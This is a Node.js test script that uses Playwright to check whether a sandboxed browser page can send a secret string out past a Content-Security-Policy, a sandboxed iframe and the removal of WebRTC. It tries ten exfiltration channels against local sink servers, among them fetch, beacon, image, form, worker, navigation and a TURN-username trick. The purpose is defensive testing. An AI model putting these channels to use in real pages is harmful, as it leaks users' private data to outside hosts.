// Can a page that has read a private file send it away? Tries ten ways out, behind the locks of
// docs/page.md section 8, against a server on this machine.
//
//     node leak.mjs        needs Playwright with Chromium

import { createHash } from 'node:crypto';
import { createSocket } from 'node:dgram';
import { createServer } from 'node:http';
import { createRequire } from 'node:module';
import { networkInterfaces } from 'node:os';

const { chromium } = createRequire(import.meta.url)('playwright');
const SECRET = 'a-line-of-the-file';

const here = Object.values(networkInterfaces())
  .flat()
  .find((a) => a.family === 'IPv4' && !a.internal)?.address ?? '127.0.0.1';
const arrived = [];
const sink = createServer((request, reply) => {
  arrived.push(request.url);
  reply.end('ok');
});
await new Promise((ready) => sink.listen(0, '0.0.0.0', ready));
const to = `http://${here}:${sink.address().port}`;

// Just enough of a TURN server to be told the user name, which may be any text.
const turn = createSocket('udp4');
turn.on('message', (packet, from) => {
  arrived.push(packet.toString('latin1'));
  if (packet.readUInt16BE(0) !== 3) return;
  const part = (type, value) => {
    const head = Buffer.alloc(4);
    head.writeUInt16BE(type, 0);
    head.writeUInt16BE(value.length, 2);
    return Buffer.concat([head, value, Buffer.alloc((4 - (value.length % 4)) % 4)]);
  };
  const body = Buffer.concat([
    part(0x09, Buffer.from([0, 0, 4, 1, 110, 111])),
    part(0x14, Buffer.from('realm')),
    part(0x15, Buffer.from('nonce')),
  ]);
  const head = Buffer.alloc(4);
  head.writeUInt16BE(0x0113, 0);
  head.writeUInt16BE(body.length, 2);
  turn.send(Buffer.concat([head, packet.subarray(4, 20), body]), from.port, from.address);
});
await new Promise((ready) => turn.bind(0, '0.0.0.0', ready));

const WAYS = {
  fetch: `await fetch('${to}/fetch-${SECRET}')`,
  beacon: `navigator.sendBeacon('${to}/beacon-${SECRET}', 'x')`,
  image: `new Image().src = '${to}/image-${SECRET}'`,
  form: `const f = document.createElement('form'); f.action = '${to}/form-${SECRET}';
    document.body.append(f); f.submit()`,
  worker: `new Worker(URL.createObjectURL(new Blob(["fetch('${to}/worker-${SECRET}')"])))`,
  'location.href': `location.href = '${to}/address-${SECRET}'`,
  'top.location': `top.location.href = '${to}/top-${SECRET}'`,
  'window.open': `window.open('${to}/open-${SECRET}')`,
  'a link': `const a = document.createElement('a'); a.href = '${to}/link-${SECRET}'; a.click()`,
  WebRTC: `const p = new RTCPeerConnection({ iceServers: [{ urls: 'turn:${here}:${
    turn.address().port}?transport=udp', username: '${SECRET}', credential: 'x' }] });
    p.createDataChannel('d'); await p.setLocalDescription(await p.createOffer())`,
};

const NO_WEBRTC = 'delete window.RTCPeerConnection; delete window.webkitRTCPeerConnection;';
const LOCKS = [
  ['no lock', false, false, false],
  ['policy', true, false, false],
  ['policy and frame', true, true, false],
  ['policy, frame, no WebRTC', true, true, true],
];

const hash = (text) => `'sha256-${createHash('sha256').update(text).digest('base64')}'`;
const quote = (text) => text.replaceAll('&', '&amp;').replaceAll('"', '&quot;');

function page([, policy, frame, without], way) {
  const script = `${without ? NO_WEBRTC : ''} onload = async () => { ${way} };`;
  const rules = `default-src 'none'; script-src ${hash(script)} 'wasm-unsafe-eval'; ` +
    "worker-src blob:; img-src data: blob:; connect-src 'none'; form-action 'none'; base-uri 'none'";
  const head = '<!doctype html><meta charset="utf-8">';
  const meta = policy ? `<meta http-equiv="Content-Security-Policy" content="${rules}">` : '';
  const body = `<body><script>${script}</script></body>`;
  if (!frame) return head + meta + body;
  return `${head}${meta}<body><iframe sandbox="allow-scripts" srcdoc="${quote(head + body)}">`;
}

let html = '';
const site = createServer((_, reply) => {
  reply.setHeader('content-type', 'text/html');
  reply.end(html);
});
await new Promise((ready) => site.listen(0, '127.0.0.1', ready));

const browser = await chromium.launch();
console.log(`Chromium ${browser.version()}. What got out:\n`);
console.log(' '.repeat(16) + LOCKS.map(([name]) => name.padEnd(26)).join(''));
for (const [name, way] of Object.entries(WAYS)) {
  const row = [];
  for (const lock of LOCKS) {
    html = page(lock, way);
    arrived.length = 0;
    const context = await browser.newContext();
    const tab = await context.newPage();
    await tab.goto(`http://127.0.0.1:${site.address().port}/`).catch(() => {});
    const patience = name === 'WebRTC' ? 1200 : 350;
    await new Promise((later) => setTimeout(later, patience));
    row.push(arrived.some((what) => what.includes(SECRET)) ? 'THE FILE' : 'nothing');
    await context.close();
  }
  console.log(name.padEnd(16) + row.map((cell) => cell.padEnd(26)).join(''));
}
await browser.close();
process.exit(0);
